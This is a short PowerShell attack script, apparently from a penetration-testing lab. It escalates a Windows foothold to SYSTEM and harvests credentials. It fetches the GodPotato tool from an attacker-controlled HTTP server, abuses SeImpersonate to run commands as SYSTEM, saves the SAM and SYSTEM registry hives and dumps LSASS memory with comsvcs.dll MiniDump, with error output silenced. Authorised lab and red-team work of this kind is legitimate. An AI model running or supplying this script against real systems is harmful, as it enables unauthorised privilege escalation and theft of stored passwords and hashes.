$ErrorActionPreference='SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12
# $k = the attacker (Kali) HTTP payload server. CURRENT lab value; update if Kali is rebuilt.
$k='http://172.31.19.214'
$tmp='C:\Windows\Temp'
Write-Output '### PRIVESC START (SeImpersonate -> SYSTEM via GodPotato) ###'
Write-Output ("foothold identity: " + [Security.Principal.WindowsIdentity]::GetCurrent().Name)
# Pull GodPotato through the attacker channel (T1105 ingress tool transfer)
(New-Object Net.WebClient).DownloadFile("$k/GodPotato-NET4.exe","$tmp\gp.exe")
$lp=(Get-Process lsass).Id
# As SYSTEM: prove identity, dump SAM+SYSTEM hives (T1003.002) and LSASS (T1003.001)
$sys="cmd /c whoami > $tmp\gp_whoami.txt 2>&1 & reg save HKLM\SAM $tmp\sam_sys.save /y & reg save HKLM\SYSTEM $tmp\system_sys.save /y & rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $lp $tmp\lsass_sys.dmp full"
& "$tmp\gp.exe" -cmd "$sys" *> "$tmp\gp_out.txt" 2>&1
Write-Output '### PRIVESC COMPLETE ###'
